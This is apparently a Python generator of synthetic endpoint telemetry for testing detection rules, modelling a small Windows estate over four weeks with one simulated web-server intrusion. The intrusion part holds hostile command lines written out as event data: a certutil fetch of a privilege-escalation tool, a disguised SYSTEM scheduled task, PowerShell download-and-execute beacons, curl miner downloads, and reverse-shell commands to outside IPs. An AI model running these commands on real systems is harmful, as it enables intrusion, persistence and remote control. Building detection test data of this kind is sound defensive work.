"""Synthetic four weeks of telemetry for a small estate, with one NemesIIS intrusion.

16 Nov to 13 Dec 2026. Deterministic for a given seed. Every event is a generic record
(Sysmon field names plus kind, time, host); the engines map it to their own schema.

The estate:
- WEB-INTRA01   intranet, classic ASP.NET with some VB.NET pages; deploys Tue and Thu evenings
- WEB-ERP01     ERP front end, classic ASP.NET; the app runs cmd.exe and powershell.exe by design
- WEB-API01     customer API on ASP.NET Core (not affected)
- WEB-PORTAL01  customer portal, classic ASP.NET C#, internet-facing; misses the 8 Dec update
- DC01, DC02, FS01, SQL01, and workstations WS-001 onward

The 8 Dec .NET update and restart makes every patched classic ASP.NET app recompile on its
first requests next morning. WEB-PORTAL01 is exploited from 9 Dec 21:14 UTC; the attacker
moves to DC01 on 12 Dec. Each attack event lists the rules that should catch it; an empty
list marks a step none of the pack's rules is meant to catch.

The benign activity is modelled, not captured from a real estate: treat the false-positive
counts as "on activity like this", not as a measured rate.
"""
import hashlib
import random
from datetime import datetime, timedelta, timezone

START = datetime(2026, 11, 16, tzinfo=timezone.utc)
DAYS = 28
PATCH_DAY = datetime(2026, 12, 8, tzinfo=timezone.utc)
EDGE_RELEASES = [datetime(2026, 11, 20, tzinfo=timezone.utc), datetime(2026, 12, 4, tzinfo=timezone.utc),
                 datetime(2026, 12, 11, tzinfo=timezone.utc)]

S32 = r"C:\Windows\System32"
NET = r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319"
TEMP_ASPNET = NET + r"\Temporary ASP.NET Files"
W3WP = S32 + r"\inetsrv\w3wp.exe"
SVCHOST = S32 + r"\svchost.exe"
SCHEDULE = SVCHOST + " -k netsvcs -p -s Schedule"
CMD = S32 + r"\cmd.exe"
PS = S32 + r"\WindowsPowerShell\v1.0\powershell.exe"
EDGE_UPDATE = r"C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe"
AGENT = r"C:\Program Files\Monitoring\agent.exe"
ORIGINAL = {"cmd.exe": "Cmd.Exe", "powershell.exe": "PowerShell.EXE", "certutil.exe": "CertUtil.exe",
            "schtasks.exe": "schtasks.exe", "whoami.exe": "whoami.exe", "csc.exe": "csc.exe", "vbc.exe": "vbc.exe"}

IIS = {"WEB-INTRA01": ("Intranet", r"C:\inetpub\intranet"), "WEB-ERP01": ("ERP", r"D:\ERP\web"),
       "WEB-API01": ("CustomerApi", r"C:\inetpub\api"), "WEB-PORTAL01": ("Portal", r"C:\inetpub\portal")}
SERVERS = list(IIS) + ["DC01", "DC02", "FS01", "SQL01"]
RELEASES = {("WEB-ERP01", "11-20"): (6, 0), ("WEB-PORTAL01", "11-25"): (5, 0), ("WEB-PORTAL01", "12-02"): (4, 0)}

DOMAINS = ["login.microsoftonline.com", "outlook.office365.com", "teams.microsoft.com", "www.google.com",
           "update.googleapis.com", "msedge.api.cdp.microsoft.com", "ctldl.windowsupdate.com",
           "settings-win.data.microsoft.com", "www.bing.com", "graph.microsoft.com", "github.com",
           "objects.githubusercontent.com", "slack.com", "zoom.us", "cdn.jsdelivr.net", "fonts.gstatic.com",
           "www.linkedin.com", "s3.amazonaws.com", "oss-cn-hangzhou.aliyuncs.com", "corp.example.local",
           "intranet.corp.example.local", "erp.corp.example.local", "wpad.corp.example.local"]
DEV_DOMAINS = ["10-20-4-17.sslip.io", "192-168-1-20.nip.io", "app.127-0-0-1.sslip.io"]
PUBLIC_POOLS = ["13.107.{}.{}", "20.190.{}.{}", "52.96.{}.{}", "142.250.{}.{}", "151.101.{}.{}",
                "104.16.{}.{}", "140.82.{}.{}", "35.186.{}.{}", "185.199.{}.{}"]


def _sha(text):
    return hashlib.sha256(text.encode()).hexdigest().upper()


class Scenario:
    def __init__(self, seed, workstations):
        self.rng = random.Random(seed)
        self.workstations = [f"WS-{i:03d}" for i in range(1, workstations + 1)]
        self.events = []

    # --- event builders --------------------------------------------------------------------

    def _add(self, kind, time, host, expect=None, **fields):
        e = dict(TestCase=f"E{len(self.events):07d}", kind=kind, time=time, host=host, **fields)
        if expect is not None:
            e.update(attack=True, expect=list(expect))
        self.events.append(e)
        return e

    def proc(self, time, host, image, cmdline, parent, parent_cli, expect=None, sha256=None):
        leaf = image.rsplit("\\", 1)[-1]
        return self._add("process", time, host, expect, Image=image, CommandLine=cmdline, ParentImage=parent,
                         ParentCommandLine=parent_cli, OriginalFileName=ORIGINAL.get(leaf.lower(), leaf),
                         Hashes=f"MD5={_sha(image)[:32]},SHA256={sha256 or _sha(image)}")

    def file(self, time, host, path, writer, expect=None):
        return self._add("file", time, host, expect, TargetFilename=path, Image=writer)

    def net(self, time, host, ip, expect=None):
        return self._add("network", time, host, expect, DestinationIp=ip)

    def dns(self, time, host, name, expect=None):
        return self._add("dns", time, host, expect, QueryName=name)

    def task(self, time, host, name, expect=None):
        return self._add("task", time, host, expect, TaskName=name)

    def at(self, day, hour_from, hour_to):
        return day + timedelta(seconds=self.rng.uniform(hour_from * 3600, hour_to * 3600))

    def public_ip(self):
        return self.rng.choice(PUBLIC_POOLS).format(self.rng.randint(1, 254), self.rng.randint(1, 254))

    # --- normal activity -------------------------------------------------------------------

    def page_compile(self, t, host, compiler, pool):
        exe = NET + "\\" + compiler
        work = rf"{TEMP_ASPNET}\root\{_sha(host)[:8].lower()}\{_sha(pool)[:8].lower()}"
        stem = "".join(self.rng.choice("abcdefghijklmnopqrstuvwxyz0123456789") for _ in range(8))
        self.proc(t, host, exe, rf'"{exe}" /noconfig @"{work}\{stem}.cmdline"', W3WP, rf'w3wp.exe -ap "{pool}"')
        self.proc(t, host, NET + r"\cvtres.exe", rf"cvtres.exe /NOLOGO /READONLY /MACHINE:IX86 /OUT:{work}\RES{stem}.tmp",
                  exe, compiler)
        self.proc(t, host, S32 + r"\conhost.exe", r"\??\C:\Windows\system32\conhost.exe 0xffffffff -ForceV1", exe, compiler)
        self.file(t, host, rf"{work}\App_Web_{stem}.dll", exe)

    def compile_burst(self, day, host, csc, vbc, hours=(8, 10)):
        pool = IIS[host][0]
        for _ in range(csc):
            self.page_compile(self.at(day, *hours), host, "csc.exe", pool)
        for _ in range(vbc):
            self.page_compile(self.at(day, *hours), host, "vbc.exe", pool)

    def server_day(self, day, host):
        weekday = day.weekday() < 5
        for hour in range(24):  # monitoring agent, hourly
            t = day + timedelta(hours=hour, minutes=self.rng.randint(0, 4))
            self.proc(t, host, S32 + r"\schtasks.exe", "schtasks.exe /query /fo csv /v", AGENT, f'"{AGENT}"')
            self.proc(t, host, CMD, 'cmd.exe /c "netstat -ano"', AGENT, f'"{AGENT}"')
            self.proc(t, host, PS, 'powershell.exe -NoProfile -Command "Get-Counter \\Processor(_Total)\\% Processor Time"',
                      AGENT, f'"{AGENT}"')
        for _ in range(self.rng.randint(60, 120)):  # services and system churn
            t = self.at(day, 0, 24)
            self.proc(t, host, self.rng.choice([SVCHOST, S32 + r"\wbem\WmiPrvSE.exe", S32 + r"\conhost.exe",
                                                S32 + r"\taskhostw.exe", S32 + r"\sppsvc.exe"]),
                      "svchost.exe -k netsvcs -p", S32 + r"\services.exe", S32 + r"\services.exe")
            self.dns(t, host, self.rng.choice(DOMAINS[5:9] + DOMAINS[19:]))
            self.net(t, host, self.rng.choice([f"10.20.{self.rng.randint(1, 9)}.{self.rng.randint(2, 250)}",
                                               self.public_ip()]))
        self.proc(self.at(day, 3, 4), host, r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.25110.5-0\MpCmdRun.exe",
                  "MpCmdRun.exe -SignatureUpdate -ScheduleJob", SVCHOST, SCHEDULE)
        for _ in range(2):
            t = self.at(day, 0, 24)
            self.proc(t, host, EDGE_UPDATE, f'"{EDGE_UPDATE}" /c', SVCHOST, SCHEDULE)
            self.dns(t, host, "msedge.api.cdp.microsoft.com")
        self.file(day + timedelta(minutes=1), host,
                  rf"C:\inetpub\logs\LogFiles\W3SVC1\u_ex{day:%y%m%d}.log" if host in IIS
                  else rf"C:\Windows\Logs\CBS\CbsPersist_{day:%Y%m%d}.log", "System")
        if host in IIS:  # nightly app pool recycle: a new w3wp.exe, no compile
            self.proc(self.at(day, 2, 2.1), host, W3WP, rf'w3wp.exe -ap "{IIS[host][0]}"', SVCHOST,
                      SVCHOST + " -k iissvcs")
        if host in ("DC01", "DC02") and weekday:  # administrators at work
            for _ in range(self.rng.randint(2, 6)):
                t = self.at(day, 9, 18)
                self.proc(t, host, CMD, "cmd.exe", r"C:\Windows\explorer.exe", "explorer.exe")
                self.proc(t, host, self.rng.choice([S32 + r"\whoami.exe", S32 + r"\net.exe", PS]),
                          self.rng.choice(["whoami /groups", 'net group "Domain Admins" /domain', "powershell.exe"]),
                          CMD, "cmd.exe")
            if day.weekday() == 0:
                self.proc(self.at(day, 10, 11), host, S32 + r"\certutil.exe",
                          r"certutil.exe -generateSSTFromWU C:\Temp\roots.sst", PS, "powershell.exe")
        if host == "SQL01":
            t = self.at(day, 1, 1.5)
            self.proc(t, host, CMD, r'cmd.exe /c "D:\Scripts\backup.cmd" FULL', r"C:\Program Files\Microsoft SQL Server\MSSQL16.MSSQLSERVER\MSSQL\Binn\SQLAGENT.EXE",
                      "SQLAGENT.EXE -i MSSQLSERVER")
            self.file(t, host, rf"E:\Backups\ERP_{day:%Y%m%d}.bak", r"C:\Program Files\Microsoft SQL Server\MSSQL16.MSSQLSERVER\MSSQL\Binn\sqlservr.exe")

    def iis_app_day(self, day, host):
        weekday = day.weekday() < 5
        pool, root = IIS[host]
        if host == "WEB-INTRA01":
            for _ in range(self.rng.randint(15, 40) if weekday else self.rng.randint(0, 3)):
                self.proc(self.at(day, 8, 19), host, r"C:\Program Files\wkhtmltopdf\bin\wkhtmltopdf.exe",
                          "wkhtmltopdf.exe --quiet - -", W3WP, f'w3wp.exe -ap "{pool}"')
            if day.weekday() in (1, 3):  # deploy at 19:00, recompile on first requests next morning
                for page in self.rng.sample(["default.aspx", "news.aspx", "people.aspx", "forms\\leave.aspx",
                                             "forms\\expenses.aspx", "it\\requests.aspx", "_vti_cnf\\default.aspx",
                                             "bin\\Intranet.dll"], 4):
                    self.file(self.at(day, 19, 19.2), host, rf"{root}\{page}", S32 + r"\Robocopy.exe")
                self.compile_burst(day + timedelta(days=1), host, self.rng.randint(2, 6),
                                   self.rng.choice([0, 0, 1, 2]))
        if host == "WEB-ERP01" and weekday:
            for n in range(self.rng.randint(3, 8)):
                t = self.at(day, 8, 18)
                cli = rf'cmd.exe /c ""D:\ERP\bin\export.bat" ORD {day:%Y%m%d} {n:03d}"'
                self.proc(t, host, CMD, cli, W3WP, f'w3wp.exe -ap "{pool}"')
                self.proc(t, host, r"D:\ERP\bin\exporter.exe", rf"exporter.exe ORD {day:%Y%m%d} {n:03d}", CMD, cli)
                self.file(t, host, rf"D:\ERP\export\ORD_{day:%Y%m%d}_{n:03d}.csv", r"D:\ERP\bin\exporter.exe")
            for _ in range(self.rng.randint(10, 25)):
                self.proc(self.at(day, 8, 18), host, PS,
                          rf"powershell.exe -NoProfile -ExecutionPolicy Bypass -File D:\ERP\scripts\print-label.ps1 -Job {self.rng.randint(10000, 99999)}",
                          W3WP, f'w3wp.exe -ap "{pool}"')
        if (host, f"{day:%m-%d}") in RELEASES:  # planned releases, compiled on first request that evening
            self.compile_burst(day, host, *RELEASES[(host, f"{day:%m-%d}")], hours=(19, 20))
        if day == PATCH_DAY and host != "WEB-PORTAL01":  # the update installs; PORTAL01's install fails
            t = self.at(day, 22, 22.5)
            self.proc(t, host, S32 + r"\wusa.exe", "wusa.exe /quiet /norestart", SVCHOST, SVCHOST + " -k netsvcs")
            self.proc(t, host, NET + r"\ngen.exe", "ngen.exe update /queue", S32 + r"\TiWorker.exe", "TiWorker.exe -Embedding")
        if day == PATCH_DAY + timedelta(days=1) and host in ("WEB-INTRA01", "WEB-ERP01"):
            self.compile_burst(day, host, 12 if host == "WEB-INTRA01" else 8, 4 if host == "WEB-INTRA01" else 0)

    def workstation_day(self, day, host):
        weekday = day.weekday() < 5
        apps = [r"C:\Program Files\Google\Chrome\Application\chrome.exe",
                r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
                r"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE",
                r"C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE",
                r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
                r"C:\Users\Public\AppData\Local\Microsoft\Teams\current\Teams.exe"]
        for _ in range(self.rng.randint(40, 90) if weekday else self.rng.randint(0, 8)):
            t = self.at(day, 8, 19)
            app = self.rng.choice(apps)
            self.proc(t, host, app, f'"{app}"', r"C:\Windows\explorer.exe", "explorer.exe")
            for _ in range(3):
                self.dns(t, host, self.rng.choice(DOMAINS))
                self.net(t, host, self.public_ip())
            if self.rng.random() < 0.3:
                self.file(t, host, rf"C:\Users\{host.lower()}\Downloads\report_{self.rng.randint(1, 9999)}.xlsx", app)
        if self.rng.random() < 0.05:  # a developer testing locally
            self.dns(self.at(day, 9, 18), host, self.rng.choice(DEV_DOMAINS))
        for _ in range(2):
            self.proc(self.at(day, 0, 24), host, EDGE_UPDATE, f'"{EDGE_UPDATE}" /ua /installsource scheduler',
                      SVCHOST, SCHEDULE)

    def edge_release(self, day):
        """Edge updates itself on every machine and registers its tasks again."""
        for host in SERVERS + self.workstations:
            t = self.at(day, 0, 24)
            guid = "{" + _sha(host + str(day))[:8] + "-" + _sha(str(day))[:4] + "-4C1E-9B3A-" + _sha(host)[:12] + "}"
            self.file(t, host, r"C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe",
                      r"C:\Program Files (x86)\Microsoft\EdgeUpdate\Install\MicrosoftEdgeUpdateSetup.exe")
            for name in ("MicrosoftEdgeUpdateTaskMachineCore", "MicrosoftEdgeUpdateTaskMachineUA"):
                self.task(t, host, "\\" + name + (guid if self.rng.random() < 0.5 else ""))
            if host in self.workstations:
                self.task(t, host, "\\GoogleUpdateTaskMachineCore" + guid)

    # --- the intrusion ---------------------------------------------------------------------

    def intrusion(self, c):
        """Indicators from references/indicators.md; commands, timing and the steps between them
        are invented. `c` holds the rule names."""
        h, pool = "WEB-PORTAL01", 'w3wp.exe -ap "Portal"'
        t = datetime(2026, 12, 9, 21, 14, 2, tzinfo=timezone.utc)
        s = lambda sec: t + timedelta(seconds=sec)  # noqa: E731
        work = rf"{TEMP_ASPNET}\root\7a1f20c4\e93b5d07"
        for i, stem in enumerate(("nemx2k1a", "nemx2k1b")):  # the injected VB code compiles, in a pair
            exe = NET + r"\vbc.exe"
            self.proc(s(i), h, exe, rf'"{exe}" /noconfig @"{work}\{stem}.cmdline"', W3WP, pool, [c.VBC])
            self.proc(s(i), h, NET + r"\cvtres.exe", rf"cvtres.exe /NOLOGO /OUT:{work}\RES{stem}.tmp", exe, "vbc.exe", [])
            self.file(s(i), h, rf"{work}\App_Web_{stem}.dll", exe, [])
        canary = "cmd.exe /c set /a 48271*13 & echo NEMESIIS-CMD-BEGIN & whoami & echo NEMESIIS-CMD-END"
        self.proc(s(3), h, CMD, canary, W3WP, pool, [c.CANARY, c.MARKER, c.SHELL])
        self.proc(s(3), h, S32 + r"\whoami.exe", "whoami", CMD, canary, [c.MARKER])
        out = r"cmd.exe /c ipconfig /all > C:\Windows\Temp\o_k3P9xQ.txt 2>&1"
        self.proc(s(120), h, CMD, out, W3WP, pool, [c.CANARY, c.SHELL])
        self.proc(s(120), h, S32 + r"\ipconfig.exe", "ipconfig /all", CMD, out, [])
        self.file(s(121), h, r"C:\Windows\Temp\o_k3P9xQ.txt", CMD, [c.FILES])
        self.file(s(300), h, r"C:\inetpub\portal\_vti_7c2e9a.aspx", W3WP, [c.VTI])

        t = datetime(2026, 12, 10, 2, 3, tzinfo=timezone.utc)
        url = "https://github.com/BeichenDream/GodPotato/releases/download/V1.20/GodPotato-NET4.exe"
        fetch = rf"cmd.exe /c certutil -urlcache -split -f {url} C:\Windows\Temp\gp.exe"
        self.proc(s(0), h, CMD, fetch, W3WP, pool, [c.SHELL])
        self.proc(s(1), h, S32 + r"\certutil.exe", rf"certutil -urlcache -split -f {url} C:\Windows\Temp\gp.exe",
                  CMD, fetch, [c.POTATO])
        self.file(s(4), h, r"C:\Windows\Temp\gp.exe", S32 + r"\certutil.exe", [c.FILES])
        create = ('schtasks /create /sc minute /mo 30 /tn MicrosoftEdgeUpdateTask4b1e '
                  r'/tr "C:\ProgramData\MicrosoftEdgeUpdate.cmd" /ru SYSTEM /f')
        run = rf'cmd.exe /c C:\Windows\Temp\gp.exe -cmd "cmd /c {create}"'
        self.proc(s(60), h, CMD, run, W3WP, pool, [c.SHELL])
        self.proc(s(61), h, r"C:\Windows\Temp\gp.exe", rf'C:\Windows\Temp\gp.exe -cmd "cmd /c {create}"', CMD, run, [c.POTATO])
        self.file(s(62), h, r"C:\ProgramData\MicrosoftEdgeUpdate.cmd", CMD, [c.FILES])
        self.proc(s(63), h, CMD, f"cmd /c {create}", r"C:\Windows\Temp\gp.exe", "gp.exe", [])
        self.proc(s(63), h, S32 + r"\schtasks.exe", create, CMD, f"cmd /c {create}", [c.TASK_CLI])
        self.task(s(63), h, r"\MicrosoftEdgeUpdateTask4b1e", [c.TASK_EVT])

        beacon = 'powershell.exe -nop -w hidden -c "iex(iwr http://c05.45-39-198-18.sslip.io/install.ps1 -UseBasicParsing)"'
        t = datetime(2026, 12, 10, 2, 33, tzinfo=timezone.utc)
        end = datetime(2026, 12, 14, tzinfo=timezone.utc)
        while t < end:  # the fake Edge task, every 30 minutes
            self.proc(t, h, CMD, r"cmd.exe /c C:\ProgramData\MicrosoftEdgeUpdate.cmd", SVCHOST, SCHEDULE, [])
            self.proc(s(1), h, PS, beacon, CMD, r"cmd.exe /c C:\ProgramData\MicrosoftEdgeUpdate.cmd", [])
            self.dns(s(1), h, "c05.45-39-198-18.sslip.io", [c.DNS])
            self.net(s(2), h, "45.39.198.18", [c.IP])
            t += timedelta(minutes=30)
        self.file(datetime(2026, 12, 10, 3, 10, tzinfo=timezone.utc), h, r"C:\ProgramData\5e1f9a3c_svc.cmd", PS, [c.FILES])

        t = datetime(2026, 12, 11, 4, 12, tzinfo=timezone.utc)
        miner = r"cmd.exe /c curl -s http://59.96.60.100:6767/f -o C:\ProgramData\f.bat & C:\ProgramData\f.bat"
        self.proc(s(0), h, CMD, miner, PS, beacon, [])
        self.proc(s(1), h, S32 + r"\curl.exe", r"curl -s http://59.96.60.100:6767/f -o C:\ProgramData\f.bat", CMD, miner, [])
        self.net(s(1), h, "59.96.60.100", [c.IP])
        self.proc(s(5), h, S32 + r"\curl.exe", r"curl -s http://38.242.137.130:7000/netsrv.exe -o C:\ProgramData\netsrv\netsrv.exe",
                  CMD, miner, [])
        self.net(s(5), h, "38.242.137.130", [c.IP])
        self.file(s(8), h, r"C:\ProgramData\netsrv\netsrv.exe", S32 + r"\curl.exe", [])
        self.proc(s(10), h, r"C:\ProgramData\netsrv\netsrv.exe", r"C:\ProgramData\netsrv\netsrv.exe -c tesst.json", CMD, miner,
                  [c.HASHES], sha256="29034AFDC04C9BA19B0C14C4F62AC3ADECEBD161366F4DCB511F170B47BC4FAA")
        for k in range(60):  # the miner's pool connections are not in the pack
            self.net(s(30 + k * 3600), h, "51.15.65.182", [])

        t = datetime(2026, 12, 12, 10, 22, tzinfo=timezone.utc)
        rev = "powershell -nop -c \"$c=New-Object Net.Sockets.TCPClient('129.226.91.205',8081);$s=$c.GetStream()\""
        self.proc(s(0), "DC01", PS, rev, S32 + r"\wbem\WmiPrvSE.exe", "wmiprvse.exe -secured -Embedding", [])
        self.net(s(1), "DC01", "129.226.91.205", [c.IP])
        conpty = ("powershell -nop -c \"IEX(IWR https://raw.githubusercontent.com/antonioCoco/ConPtyShell/master/"
                  "Invoke-ConPtyShell.ps1 -UseBasicParsing); Invoke-ConPtyShell 38.102.85.181 443\"")
        self.proc(s(2580), "DC01", PS, conpty, PS, rev, [])
        self.net(s(2581), "DC01", "38.102.85.181", [c.IP])

        t = datetime(2026, 12, 13, 1, 40, tzinfo=timezone.utc)
        self.dns(s(0), h, "kaquanhao.oss-cn-hongkong.aliyuncs.com", [c.DNS])
        self.net(s(1), h, "47.75.18.6", [])
        self.file(s(3), h, r"C:\ProgramData\Microsoft\nuke\svchost.exe", PS, [])
        self.proc(s(5), h, r"C:\ProgramData\Microsoft\nuke\svchost.exe", r"C:\ProgramData\Microsoft\nuke\svchost.exe",
                  PS, beacon, [c.HASHES], sha256="5CA0E85CCAE777EE3E0FFCF3588BC7FE03229753F4E9E49331426EF7A28C1257")
        for k in range(21):  # ransomware beacon, hourly, to the end of 13 Dec
            self.net(s(4800 + k * 3600), h, "198.211.104.54", [c.IP])


def generate(rule_names, seed=2026, workstations=20):
    """All events, sorted by time. `rule_names` maps VBC, CANARY, ... to rule file names."""
    sc = Scenario(seed, workstations)
    for d in range(DAYS):
        day = START + timedelta(days=d)
        for host in SERVERS:
            sc.server_day(day, host)
            if host in IIS:
                sc.iis_app_day(day, host)
        for host in sc.workstations:
            sc.workstation_day(day, host)
        if day in EDGE_RELEASES:
            sc.edge_release(day)
    sc.intrusion(rule_names)
    return sorted(sc.events, key=lambda e: e["time"])
